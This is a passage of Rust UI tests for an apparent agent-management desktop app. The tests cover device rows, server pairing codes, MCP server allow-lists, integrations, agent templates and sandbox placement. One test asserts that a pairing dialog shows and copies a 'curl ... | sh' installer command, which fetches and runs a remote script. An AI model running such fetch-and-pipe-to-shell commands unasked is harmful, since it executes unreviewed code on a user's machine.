            // What this computer said of itself; the other is off and isn't asked.
            "8.0 of 32 GB memory free · 250 GB disk free · 12 cores",
        ] {
            assert!(texts.iter().any(|t| t == words), "missing {words}: {texts:?}");
        }
        // Someone put away lives nowhere, and with no Cloud machine there is no Cloud.
        assert!(!texts.iter().any(|t| t == "Retired" || t == "Cloud"), "{texts:?}");
        // Each row says how its agent stands by the rule its seat in the office goes by (needing the person and having failed come before being away with its computer or asleep with its machine), and counts what waits for the person.
        let mut row = |name: &str| {
            let at = app.find(&format!("role:button \"{name}, On the computer\"")).unwrap_or_else(|| panic!("no row for {name}"));
            let options = zgx_script::driver::TreeOptions { budget: 100_000, ..Default::default() };
            let (lines, hidden) = zgx_script::driver::tree_lines(&app.ui, &app.handle, Some(at), &options);
            zgx_script::driver::tree_lines_text(&lines, hidden)
        };
        let scout = row("Scout");
        assert!(scout.contains("\"Awaiting input\"") && scout.contains("text \"1\""), "what waits for the person is counted on its row: {scout}");
        let otto = row("Otto");
        assert!(otto.contains("\"Failed\"") && otto.contains("text \"1\""), "what went wrong waits for the person too, as the tab counts it: {otto}");
        assert!(row("Ada").contains("\"Idle\""));
        {
            let asked = asked.borrow();
            let stats: Vec<&Json> = asked.iter().filter(|(name, _)| name == "roster.device_stats").map(|(_, args)| args).collect();
            assert_eq!(stats, vec![&json!({ "device": "mac" })], "{asked:?}");
        }

        // A machine is stopped from here, and an agent's row opens its page.
        app.click("#device-machine-boxed >> role:button \"Stop\"");
        app.frames(20);
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("roster.sandbox_action".to_owned(), json!({ "device": "sbx-2", "action": "stop" })))
        );
        app.click("role:button \"Otto, On the computer\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert!(app.texts().iter().any(|t| t.starts_with("Releases")), "{:?}", app.texts());
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn the_person_says_how_readily_a_computer_takes_new_agents() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.open");
        app.frames(30);
        go(&app, "/devices");
        app.frames(40);
        assert_eq!(app.error(), None);

        // Each computer says how it stands, and the person changes it there.
        assert!(app.find("#agent-device-mac >> role:button \"New agents on MacBook Pro\"").is_some(), "{}", app.tree());
        app.click("#agent-device-box >> role:button \"New agents on devbox\"");
        app.frames(20);
        for words in ["Preferred", "Normal", "Rarely", "Only by hand", "Only when no other computer can"] {
            assert!(has(&mut app, words), "missing {words}: {:?}", app.texts());
        }
        // The fourth of the four: only by hand.
        app.click("#select-option-4");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("sessions.set_device_placement".to_owned(), json!({ "id": "box", "placement": "manual" })))
        );

        // What the device row says is what the card shows.
        app.key(zgx::input::Key::Escape);
        app.frames(20);
        app.host.run_command("agents_page.prefer_box");
        app.frames(20);
        let tree = app.tree();
        let card = tree.split("#agent-device-box").nth(1).unwrap_or_default();
        assert!(card.lines().take(8).any(|line| line.contains("text \"Preferred\"")), "{tree}");

        // A new agent starts out on the computer the person prefers, and they may still pick another.
        go(&app, "/office");
        app.frames(20);
        app.click("role:button \"New agent\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        app.fill("role:textbox \"Name\"", "Mail");
        app.click("role:button \"Create agent\"");
        app.frames(20);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!((name.as_str(), args["agent"]["homeDeviceId"].as_str()), ("roster.save", Some("box")), "{args}");
        }

        // With every computer the person's to pick, the editor opens on this one: it is the person picking.
        app.host.run_command("agents_page.all_by_hand");
        app.host.run_command("agents_page.open");
        app.frames(30);
        app.click("role:button \"New agent\"");
        app.frames(30);
        app.fill("role:textbox \"Name\"", "Post");
        app.click("role:button \"Create agent\"");
        app.frames(20);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!((name.as_str(), args["agent"]["homeDeviceId"].as_str()), ("roster.save", Some("mac")), "{args}");
        }
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_server_is_read_by_whether_it_signed_in_and_its_code_by_when_it_runs_out() {
        let listed = json!({ "servers": [
            { "deviceId": "srv-up", "name": "build box", "enrolled": true, "createdAt": 1_772_438_400_500_i64, "enrolledAt": 1_772_438_460_000_i64 },
            { "deviceId": "srv-wait", "name": " ", "createdAt": 0 },
        ] });
        assert_eq!(
            servers_shown(&listed),
            json!([
                { "deviceId": "srv-up", "name": "build box", "enrolled": true, "created": 1_772_438_400 },
                { "deviceId": "srv-wait", "enrolled": false, "created": 0 },
            ])
        );
        // Nothing heard, or an engine from before servers.
        assert_eq!(servers_shown(&Json::Null), json!([]));
        let added = json!({ "deviceId": "srv-new", "enrolled": false, "createdAt": 4000, "code": "ABCD-EFGH", "expiresAt": 604_000 });
        assert_eq!(
            added_server_shown(&added),
            json!({ "deviceId": "srv-new", "enrolled": false, "created": 4, "code": "ABCD-EFGH", "expires": 604 })
        );
    }

    #[test]
    fn the_person_adds_a_server_with_a_code_and_sends_one_away() {
        SERVERS.with(|kept| {
            *kept.borrow_mut() = json!([
                { "deviceId": "srv-up", "name": "build box", "enrolled": true, "created": 1 },
                { "deviceId": "srv-wait", "enrolled": false, "created": 2 },
            ]);
        });
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages_in_a_window(asked.clone());
        let desktop = app.desktop.clone().expect("a window");
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.open");
        app.frames(30);
        go(&app, "/devices");
        app.frames(40);
        assert_eq!(app.error(), None);

        // One still expected waits in the list; one that signed in and was never seen since says so.
        for (server, words) in [
            ("srv-wait", "Unnamed server"),
            ("srv-wait", "Waiting for it to sign in"),
            ("srv-up", "build box"),
            ("srv-up", "Signed in, not online yet"),
        ] {
            assert!(app.find(&format!("#agent-server-{server} >> \"{words}\"")).is_some(), "missing {words}:\n{}", app.tree());
        }

        // Once it is on, it is a computer like the others, and only it is sent away from here.
        app.host.run_command("agents_page.server_up");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert!(app.find("#agent-server-srv-up").is_none(), "{}", app.tree());
        assert!(app.find("#agent-device-srv-up >> role:button \"Remove build box\"").is_some(), "{}", app.tree());
        assert!(app.find("#agent-device-box >> role:button \"Remove devbox\"").is_none(), "{}", app.tree());

        // A name too long is said so, and asks for nothing.
        app.click("role:button \"Add a server\"");
        app.frames(20);
        assert!(has(&mut app, "For a computer with no screen to sign in on. You get a code to enter there."), "{:?}", app.texts());
        app.fill("role:textbox \"Name\"", &"x".repeat(65));
        app.frames(10);
        assert!(has(&mut app, "Use 64 characters or fewer."), "{:?}", app.texts());
        let adds = |asked: &Rc<RefCell<Vec<(String, Json)>>>| asked.borrow().iter().filter(|(name, _)| name == "roster.add_server").count();
        app.click("role:button \"Get a code\"");
        app.frames(10);
        assert_eq!(adds(&asked), 0, "{:?}", asked.borrow());

        // What the account refuses is said, and the dialog stays for another try.
        app.fill("role:textbox \"Name\"", "one too many");
        app.click("role:button \"Get a code\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        for words in ["Couldn't add the server", "You have 16 servers already. Remove one first."] {
            assert!(has(&mut app, words), "missing {words}: {:?}", app.texts());
        }

        // Added, it shows its code, how long the code works, and the one line for where it runs: a new Linux server first.
        app.fill("role:textbox \"Name\"", "  rack 2 ");
        app.click("role:button \"Get a code\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert_eq!(asked.borrow().last().cloned(), Some(("roster.add_server".to_owned(), json!({ "name": "rack 2" }))));
        for words in [
            "Sign in on the server",
            "ABCD-EFGH",
            "curl -fsS https://wavex.codes/install.sh | sh -s -- --pair",
            "The code works once and runs out in 10 minutes.",
        ] {
            assert!(has(&mut app, words), "missing {words}: {:?}", app.texts());
        }
        assert!(!has(&mut app, "wavex pair"), "one command at a time: {:?}", app.texts());
        app.click("role:button \"Copy Linux installer\"");
        assert!(app.wait_until(|_| desktop.clipboard() == "curl -fsS https://wavex.codes/install.sh | sh -s -- --pair"));
        // Already installed: the command for that, alone.
        app.click("role:dialog >> role:radio \"Already installed\"");
        app.frames(10);
        assert!(has(&mut app, "wavex pair"), "{:?}", app.texts());
        app.click("role:button \"Copy the command\"");
        assert!(app.wait_until(|_| desktop.clipboard() == "wavex pair"));
        app.click("role:dialog >> role:button \"Done\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert!(app.find("#agent-server-srv-new >> \"rack 2\"").is_some(), "{}", app.tree());

        // One still expected holds nothing: it goes without asking.
        app.click("#agent-server-srv-wait >> role:button \"Remove Unnamed server\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert_eq!(asked.borrow().last().cloned(), Some(("roster.remove_server".to_owned(), json!({ "device": "srv-wait" }))));
        assert!(app.find("#agent-server-srv-wait").is_none(), "{}", app.tree());
        assert!(app.find("#agent-server-srv-new").is_some(), "{}", app.tree());

        // One that signed in asks first, and says what stays behind.
        let before = asked.borrow().len();
        app.click("#agent-device-srv-up >> role:button \"Remove build box\"");
        app.frames(20);
        assert!(has(&mut app, "Remove “build box”?"), "{:?}", app.texts());
        assert!(
            has(&mut app, "It is signed out and can't reach your account any more. Its chats stay, so you can still read them, and nothing on the server itself is deleted."),
            "{:?}",
            app.texts()
        );
        app.click("role:dialog >> role:button \"Cancel\"");
        app.frames(20);

        // An agent at home on it is named before it goes, not left without a computer unsaid.
        app.host.run_command("agents_page.server_home");
        app.frames(30);
        app.click("#agent-device-srv-up >> role:button \"Remove build box\"");
        app.frames(20);
        assert!(
            has(&mut app, "It is signed out and can't reach your account any more. Rack lives on it and needs another computer before it can work again. Its chats stay, so you can still read them, and nothing on the server itself is deleted."),
            "{:?}",
            app.texts()
        );
        assert_eq!(asked.borrow().len(), before);
        app.click("role:dialog >> role:button \"Remove server\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        // One call sends it away. The engine takes its device in that same call, so nothing asks for the card a second
        // time: it stays until the engine's devices come without it, also for a server that was on.
        assert_eq!(asked.borrow()[before..].to_vec(), vec![("roster.remove_server".to_owned(), json!({ "device": "srv-up" }))]);
        assert!(app.find("#agent-device-srv-up").is_some(), "{}", app.tree());
        app.host.run_command("agents_page.server_gone");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert!(app.find("#agent-device-srv-up").is_none(), "{}", app.tree());
        assert!(app.find("#agent-device-box").is_some(), "{}", app.tree());
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn the_person_names_the_mcp_servers_an_agent_may_call() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.servers");
        app.host.run_command("agents_page.open");
        app.frames(30);

        // A new agent may call every server, and saying nothing else leaves it so.
        app.click("role:button \"New agent\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        more(&mut app);
        assert!(has(&mut app, "May call every MCP server"), "{:?}", app.texts());
        assert!(app.find("#agent-edit-servers >> role:switch \"Linear\"").is_none(), "{}", app.tree());
        reach(&mut app, "role:textbox \"Name\"");
        app.fill("role:textbox \"Name\"", "Mail");
        app.click("role:button \"Create agent\"");
        app.frames(20);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!(name, "roster.save");
            assert!(args["agent"].get("allowedServers").is_none(), "{args}");
        }

        // Scout may call Linear and one this computer doesn't have. What is switched here changes; the other stays.
        app.host.run_command("agents_page.edit_scout");
        app.frames(30);
        more(&mut app);
        assert_eq!(app.error(), None);
        assert!(has(&mut app, "Turned off in Settings, under MCP."), "{:?}", app.texts());
        press(&mut app, "#agent-edit-servers >> role:switch \"Notion\"");
        press(&mut app, "#agent-edit-servers >> role:switch \"Linear\"");
        app.frames(10);
        app.click("role:dialog >> role:button \"Save\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!((name.as_str(), args["id"].as_str()), ("roster.save", Some("scout")));
            assert_eq!(args["agent"]["allowedServers"], json!(["notion", "elsewhere"]), "{args}");
        }

        // Every server again: the limit goes.
        app.host.run_command("agents_page.edit_scout");
        app.frames(30);
        more(&mut app);
        press(&mut app, "#agent-edit-servers >> role:switch \"May call every MCP server\"");
        app.frames(10);
        assert!(app.find("#agent-edit-servers >> role:switch \"Linear\"").is_none(), "{}", app.tree());
        app.click("role:dialog >> role:button \"Save\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        {
            let asked = asked.borrow();
            let (_, args) = asked.last().expect("a save");
            assert_eq!(args["agent"]["allowedServers"], json!("all"), "{args}");
        }
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn the_person_connects_and_disconnects_their_accounts_in_settings() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages_with(asked.clone(), two_apps());
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.integrations");
        app.frames(40);
        assert_eq!(app.error(), None);
        let texts = app.texts();
        for words in ["Outlook", "Connected", "SharePoint", "Not connected"] {
            assert!(texts.iter().any(|t| t == words), "missing {words}: {texts:?}");
        }

        // Connecting hands the sign-in page to the browser.
        app.click("role:button \"Connect\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        {
            let asked = asked.borrow();
            assert!(asked.contains(&("integrations.connect".to_owned(), json!({ "app": "sharepoint" }))), "{asked:?}");
            assert!(asked.contains(&("open_url".to_owned(), json!("https://connect.test/sharepoint"))), "{asked:?}");
        }

        // Disconnecting asks first.
        app.click("role:button \"Disconnect\"");
        app.frames(20);
        assert!(has(&mut app, "Disconnect Outlook?"), "{:?}", app.texts());
        app.click("role:dialog >> role:button \"Disconnect\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("integrations.disconnect".to_owned(), json!({ "id": "ca_1" })))
        );
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn settings_say_so_where_there_are_no_integrations() {
        let mut app = pages(Rc::new(RefCell::new(Vec::new())));
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.integrations");
        app.frames(40);
        assert_eq!(app.error(), None);
        assert!(has(&mut app, "No integrations here"), "{:?}", app.texts());
        assert!(app.find("role:button \"Connect\"").is_none(), "{}", app.tree());
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_new_agent_is_saved_as_the_person_filled_it_in() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.open");
        app.frames(30);
        app.click("role:button \"New agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        // No name, no agent.
        app.click("role:button \"Create agent\"");
        app.frames(10);
        assert!(has(&mut app, "Give it a name."), "{:?}", app.texts());
        assert!(asked.borrow().is_empty(), "{:?}", asked.borrow());

        app.fill("role:textbox \"Name\"", "Nova");
        app.fill("role:textbox \"Role\"", "Inbox");
        app.click("role:button \"Create agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        let asked = asked.borrow();
        let (name, args) = asked.last().expect("a save");
        assert_eq!(name, "roster.save");
        assert!(args["id"].is_null(), "a new agent takes an id of its own: {args}");
        assert_eq!((args["agent"]["name"].as_str(), args["agent"]["role"].as_str()), (Some("Nova"), Some("Inbox")));
        assert_eq!(args["agent"]["homeDeviceId"], json!("mac"), "it runs on this computer unless told otherwise");
        assert_eq!(args["agent"]["chief"], json!(false));
        // Where there are no integrations, the editor offers none and a save says nothing of them.
        assert!(args["agent"].get("allowedIntegrations").is_none(), "{args}");
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_new_agent_can_start_from_a_template_that_fills_in_what_it_is_for() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.open");
        app.frames(30);
        app.click("role:button \"New agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert!(has(&mut app, "Start from"), "{:?}", app.texts());

        // A name the person already gave stays; the rest is the template's.
        app.fill("role:textbox \"Name\"", "Lexi");
        app.click("#agent-edit >> role:button \"Research\"");
        app.frames(10);
        // Ada is the chief already, so the chief's template makes no second one.
        app.click("#agent-edit >> role:button \"Chief\"");
        app.frames(10);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!(name, "roster.save");
            let agent = &args["agent"];
            assert_eq!((agent["name"].as_str(), agent["role"].as_str()), (Some("Lexi"), Some("Runs the team and hands out work")));
            assert!(agent["instructions"].as_str().is_some_and(|told| told.starts_with("You run this team for the person.")), "{agent}");
            assert_eq!(agent["chief"], json!(false));
        }
        assert_eq!(warned(&app), Vec::<String>::new());
    }
    #[test]
    fn an_agent_is_kept_as_a_template_file_and_a_new_one_starts_from_it() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages_in_a_window(asked.clone());
        let desktop = app.desktop.clone().expect("a window");
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("scout.wavex-agent.json");
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.open");
        app.frames(30);

        // Scout, as a file: who it is and how it works, and nothing it may reach.
        app.host.run_command("agents_page.edit_scout");
        app.frames(30);
        more(&mut app);
        desktop.save_to(&file);
        press(&mut app, "role:button \"Save as a template…\"");
        assert!(app.wait_until(|_| file.exists()), "{:?}", app.error());
        app.frames(10);
        assert_eq!(app.error(), None);
        assert_eq!(desktop.asked().last().and_then(|asked| asked.file_name.clone()).as_deref(), Some("scout.wavex-agent.json"));
        let kept: Json = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
        assert_eq!((kept["kind"].as_str(), kept["version"].as_i64(), kept["name"].as_str(), kept["role"].as_str()), (Some("wavex-agent"), Some(1), Some("Scout"), Some("Research")));
        for never in ["allowedIntegrations", "allowedServers", "chief", "id", "homeDeviceId"] {
            assert!(kept.get(never).is_none(), "a template says nothing of {never}: {kept}");
        }
        app.click("role:dialog >> role:button \"Cancel\"");
        assert!(app.wait_until(|app| app.find("role:button \"New agent\"").is_some()), "{}", app.tree());
        app.frames(20);

        // A file someone edited to say more than a template does: the editor takes who the agent is and no more.
        std::fs::write(
            &file,
            json!({ "kind": "wavex-agent", "version": 1, "name": "  Scout Two ", "role": "Reads the mail", "instructions": "Read it twice.", "hue": "teal",
                    "chief": true, "allowedIntegrations": ["outlook"], "allowedServers": ["linear"], "homeDeviceId": "elsewhere" })
            .to_string(),
        )
        .unwrap();
        app.click("role:button \"New agent\"");
        app.frames(30);
        desktop.pick([file.clone()]);
        app.click("#agent-edit >> role:button \"From a file…\"");
        assert!(app.wait_until(|app| has(app, "Read it twice.")), "{:?} {:?}", app.error(), app.texts());
        app.click("role:button \"Create agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!(name, "roster.save");
            let agent = &args["agent"];
            assert_eq!((agent["name"].as_str(), agent["role"].as_str(), agent["instructions"].as_str()), (Some("Scout Two"), Some("Reads the mail"), Some("Read it twice.")));
            assert_eq!(agent["icon"]["hue"], json!("teal"));
            assert_eq!(agent["chief"], json!(false), "a file names no chief");
            assert_eq!(agent["homeDeviceId"], json!("mac"), "nor where an agent runs");
            assert!(agent.get("allowedIntegrations").is_none() && agent.get("allowedServers").is_none(), "nor what it may reach: {agent}");
        }
        let saves = asked.borrow().len();

        // Any other file is said to be none, and the editor stays as it was.
        std::fs::write(&file, r#"{ "kind": "theme", "name": "Not an agent" }"#).unwrap();
        app.host.run_command("agents_page.open");
        assert!(app.wait_until(|app| app.find("role:button \"New agent\"").is_some()), "{}", app.tree());
        app.click("role:button \"New agent\"");
        app.frames(30);
        app.fill("role:textbox \"Name\"", "Kept");
        desktop.pick([file.clone()]);
        app.click("#agent-edit >> role:button \"From a file…\"");
        assert!(app.wait_until(|app| has(app, "That file isn't an agent template")), "{:?} {:?}", app.error(), app.texts());
        std::fs::write(&file, "not json at all").unwrap();
        desktop.pick([file.clone()]);
        app.click("#agent-edit >> role:button \"From a file…\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        let asked = asked.borrow();
        assert_eq!(asked.len(), saves + 1);
        assert_eq!(asked.last().unwrap().1["agent"]["name"], json!("Kept"));
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn the_voices_and_what_a_sandbox_is_asked_are_shaped_for_the_pages_and_the_engine() {
        // The voices are the voice device's own list.
        assert_eq!(voices().as_array().map(Vec::len), Some(wavex_proto::voice::DEFAULT_VOICES.len()));
        // A machine another computer keeps is acted on through that computer, and one that keeps none says so.
        assert_eq!(sandbox_asked("sbx-1", "stop", ""), json!({ "deviceId": "sbx-1", "action": "stop" }));
        assert_eq!(sandbox_asked("sbx-1", "stop", "box"), json!({ "deviceId": "sbx-1", "action": "stop", "targetDeviceId": "box" }));
        assert_eq!(sandboxes_elsewhere(Err("This device runs no sandboxes".into())), Ok(json!({ "known": true, "none": true, "sandboxes": [] })));
        // An engine that answers with no machines and why says the same as an older one that refuses.
        let unavailable = json!({ "sandboxes": [], "unavailable": "This version of Wavex can't run sandboxes on this computer yet" });
        assert_eq!(sandboxes_elsewhere(Ok(unavailable)), Ok(json!({ "known": true, "none": true, "sandboxes": [] })));
        assert_eq!(sandboxes_elsewhere(Ok(json!({ "sandboxes": [], "unavailable": null }))).map(|kept| kept["none"].clone()), Ok(Json::Null));
        assert_eq!(sandboxes_elsewhere(Ok(json!({ "sandboxes": [] }))).map(|kept| kept["known"].clone()), Ok(json!(true)));
        assert!(sandboxes_elsewhere(Err("offline".into())).is_err());
        // A model taken away again clears the agent's config.
        assert_eq!(patch_of(json!({ "config": "", "voice": "" }), &AGENT_CLEARED), json!({ "config": null, "voice": null }));
        assert_eq!(patch_of(json!({ "orderKey": "" }), &GROUP_CLEARED), json!({ "orderKey": null }));
    }

    #[test]
    fn a_new_agent_is_made_for_the_computer_itself_or_for_a_sandbox_on_the_computer_picked() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        for command in ["team", "signed_in", "sandboxes_here", "hosts"] {
            app.host.run_command(&format!("agents_page.{command}"));
        }
        // Said nothing, it runs on this computer itself.
        making(&mut app, "Nova");
        app.click("role:button \"Create agent\"");
        app.frames(20);
        let agent = last_save(&asked)["agent"].clone();
        assert_eq!((agent["homeDeviceId"].as_str(), agent["place"].as_str()), (Some("mac"), Some("host")), "{agent}");

        // In a sandbox on this computer, which can run one.
        making(&mut app, "Apart");
        app.click("#agent-edit >> role:button \"Where it works\"");
        app.frames(20);
        assert!(has(&mut app, "In a Box of its own on MacBook Pro, with its folder shared in."), "{:?}", app.texts());
        app.click("#select-option-2");
        app.frames(20);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        let agent = last_save(&asked)["agent"].clone();
        assert_eq!((agent["homeDeviceId"].as_str(), agent["place"].as_str()), (Some("mac"), Some("sandbox")), "{agent}");

        // And in one on the other computer, picked first.
        making(&mut app, "Away");
        choose(&mut app, "Runs on", 2);
        choose(&mut app, "Where it works", 2);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        let agent = last_save(&asked)["agent"].clone();
        assert_eq!((agent["homeDeviceId"].as_str(), agent["place"].as_str()), (Some("box"), Some("sandbox")), "{agent}");
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_place_an_agent_cant_run_in_is_locked_and_says_why() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.team");
        // Signed out, neither kind of private machine can join the workspace.
        making(&mut app, "Nova");
        app.click("#agent-edit >> role:button \"Where it works\"");
        app.frames(20);
        for words in ["Sign in to Wavex to give an agent a Box.", "Sign in to Wavex to use a private Cloud machine."] {
            assert!(has(&mut app, words), "missing {words}: {:?}", app.texts());
        }
        // Pressing a locked one picks nothing.
        app.click("#select-option-2");
        app.frames(10);
        app.click("#select-option-3");
        app.frames(10);
        app.click("#select-option-1");
        app.frames(20);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        assert_eq!(last_save(&asked)["agent"]["place"], json!("host"));

        // Signed in on a computer that can't run Boxes, it is the engine's own sentence.
        app.host.run_command("agents_page.signed_in");
        app.host.run_command("agents_page.no_sandboxes_here");
        making(&mut app, "Nova");
        app.click("#agent-edit >> role:button \"Where it works\"");
        app.frames(20);
        assert!(has(&mut app, "Turn on virtualization in this computer's firmware to use Boxes."), "{:?}", app.texts());
        app.click("#select-option-1");
        app.frames(20);

        // A sandbox picked here doesn't follow the agent to a computer that runs none.
        app.host.run_command("agents_page.sandboxes_here");
        app.host.run_command("agents_page.plain_box");
        app.frames(10);
        choose(&mut app, "Where it works", 2);
        choose(&mut app, "Runs on", 2);
        app.click("#agent-edit >> role:button \"Where it works\"");
        app.frames(20);
        assert!(has(&mut app, "devbox can't run Boxes."), "{:?}", app.texts());
        app.click("#select-option-1");
        app.frames(20);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        let agent = last_save(&asked)["agent"].clone();
        assert_eq!((agent["homeDeviceId"].as_str(), agent["place"].as_str()), (Some("box"), Some("host")), "{agent}");

        // A computer whose Wavex is from before agents isn't offered: with one computer left there is nothing to pick.
        app.host.run_command("agents_page.old_box");
        making(&mut app, "Nova");
        assert!(app.find("#agent-edit >> role:button \"Runs on\"").is_none(), "{}", app.tree());
        assert!(app.find("#agent-edit >> role:button \"Where it works\"").is_some(), "{}", app.tree());
        assert_eq!(app.error(), None);
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn an_agent_that_exists_shows_where_it_runs_and_a_save_says_nothing_of_it() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        for command in ["signed_in", "hosts", "boxed_running", "open"] {
            app.host.run_command(&format!("agents_page.{command}"));
        }
        app.frames(30);
        app.host.run_command("agents_page.edit_boxed");
        app.frames(30);
        assert_eq!(app.error(), None);
        for words in ["MacBook Pro · In its own Box", "Where an agent runs is set when it's made."] {
            assert!(has(&mut app, words), "missing {words}: {:?}", app.texts());
        }
        for picker in ["Runs on", "Where it works"] {
            assert!(app.find(&format!("#agent-edit >> role:button \"{picker}\"")).is_none(), "{picker}: {}", app.tree());
        }
        app.click("role:dialog >> role:button \"Save\"");
        app.frames(20);
        let args = last_save(&asked);
        assert_eq!(args["id"], json!("boxed"));
        for never in ["homeDeviceId", "place"] {
            assert!(args["agent"].get(never).is_none(), "a save moves no agent: {args}");
        }
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn the_person_picks_the_model_an_agents_chats_start_with_what_it_may_do_and_its_voice() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        for command in ["team", "catalog", "voices"] {
            app.host.run_command(&format!("agents_page.{command}"));
        }
        making(&mut app, "Nova");
        // The models offered are those of the computer it will run on.
        assert_eq!(looked(&app).last().map(String::as_str), Some("mac"));
        more(&mut app);
        // What it may do is kept with its model: none chosen, none to set.
        assert!(has(&mut app, "Choose a model to set this."), "{:?}", app.texts());
        press(&mut app, "#agent-edit >> role:button \"Model\"");
        app.frames(20);
        assert_eq!(app.error(), None, "the picker opened");
        app.click("role:option \"Opus\"");
        app.frames(20);
        assert_eq!(app.error(), None, "a model picked");
        app.key(zgx::input::Key::Escape);
        app.frames(20);
        assert_eq!(app.error(), None, "the picker closed");
        assert!(app.find("role:button \"Create agent\"").is_some(), "the editor stays open: {}", app.tree());
        choose(&mut app, "May do without asking", 1);
        choose(&mut app, "Voice", 3);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        let agent = last_save(&asked)["agent"].clone();
        // The model comes with the level it thinks at unless told otherwise.
        assert_eq!(
            agent["config"],
            json!({ "harness": "claude-code", "model": "opus", "reasoning": "medium", "sandbox": "workspace-write", "access": "supervised" }),
            "{agent}"
        );
        assert_eq!(agent["voice"], json!("maple"));
        // Closed, the editor hands the models back as they were.
        assert_eq!(looked(&app).last().map(String::as_str), Some("here"));

        // A new agent with no model named says nothing of one, and has the voice device's own voice.
        making(&mut app, "Plain");
        app.click("role:button \"Create agent\"");
        app.frames(20);
        let agent = last_save(&asked)["agent"].clone();
        assert!(agent.get("config").is_none(), "{agent}");
        assert_eq!(patch_of(agent, &AGENT_CLEARED)["voice"], Json::Null);
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn editing_an_agent_preserves_a_supervised_config_with_the_harness_default_model() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.configured");
        app.host.run_command("agents_page.open");
        app.frames(20);
        let roster = app.host.shared("roster", Value::Nil);
        let mut now = value_json(&roster.signal().get());
        let scout = now["agents"].as_array_mut().unwrap().iter_mut().find(|a| a["id"] == "scout").unwrap();
        scout["config"] = json!({"harness": "codex", "sandbox": "workspace-write", "access": "supervised"});
        roster.set(json_value(&now));
        app.frames(20);
        app.host.run_command("agents_page.edit_scout");
        app.frames(20);
        app.fill("role:textbox \"Role\"", "Reader");
        app.click("role:dialog >> role:button \"Save\"");
        app.frames(20);
        let patch = last_save(&asked);
        assert_eq!(patch["agent"]["role"], "Reader");
        assert!(patch["agent"].get("config").is_none(), "{patch}");
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
